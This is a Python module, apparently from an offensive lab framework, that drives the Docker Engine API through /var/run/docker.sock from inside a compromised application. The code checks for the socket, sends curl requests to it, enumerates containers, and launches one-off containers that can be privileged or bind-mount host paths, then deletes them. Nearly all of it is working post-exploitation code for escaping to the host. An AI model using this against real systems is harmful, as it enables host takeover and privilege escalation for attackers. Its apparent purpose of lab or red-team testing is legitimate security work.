"""Minimal Docker Engine API client driven from inside a compromised app."""
from __future__ import annotations

import base64
import json

from context import AttackContext

SOCKET = "/var/run/docker.sock"


def available(ctx: AttackContext) -> bool:
    result = ctx.exec(f"test -S {SOCKET} && echo yes || echo no", timeout=10)
    return result.available and "yes" in result.stdout


def request(ctx: AttackContext, method: str, path: str, body=None, timeout: int = 30) -> str:
    cmd = (
        f"curl -s -m {int(timeout)} -X {method} "
        f"--unix-socket {SOCKET} http://localhost{path}"
    )
    if body is not None:
        blob = base64.b64encode(json.dumps(body).encode("utf-8")).decode("ascii")
        cmd = (
            f"echo {blob} | base64 -d > /tmp/docker-body.json; "
            f"{cmd} -H 'Content-Type: application/json' --data @/tmp/docker-body.json"
        )
    return ctx.exec(cmd, timeout=timeout + 10).stdout


def containers(ctx: AttackContext) -> list:
    raw = request(ctx, "GET", "/containers/json?all=1")
    try:
        return json.loads(raw)
    except (ValueError, TypeError):
        return []


def run_once(ctx: AttackContext, image: str, argv: list[str], binds: list[str] | None = None,
             timeout: int = 30, user: str | None = None, privileged: bool = False) -> str:
    host_config = {"Binds": binds or []}
    if privileged:
        host_config["Privileged"] = True
    body = {
        "Image": image,
        "Cmd": argv,
        "Tty": True,
        "AttachStdout": True,
        "AttachStderr": True,
        "HostConfig": host_config,
    }
    if user is not None:
        body["User"] = user
    raw = request(ctx, "POST", "/containers/create", body)
    try:
        container_id = json.loads(raw)["Id"]
    except (ValueError, KeyError, TypeError):
        return ""
    request(ctx, "POST", f"/containers/{container_id}/start", timeout=20)
    request(ctx, "POST", f"/containers/{container_id}/wait", timeout=timeout)
    logs = request(ctx, "GET", f"/containers/{container_id}/logs?stdout=1&stderr=1", timeout=20)
    request(ctx, "DELETE", f"/containers/{container_id}?force=1", timeout=20)
    return logs


def app_containers(ctx: AttackContext) -> list:
    found = []
    for item in containers(ctx):
        labels = item.get("Labels") or {}
        if labels.get("lab.app"):
            found.append(
                {
                    "id": item.get("Id"),
                    "app": labels.get("lab.app"),
                    "mode": labels.get("lab.mode"),
                }
            )
    return found


def mode_from_env(env_name: str) -> str:
    if env_name.startswith("container-"):
        return env_name.split("-", 1)[1]
    return ""
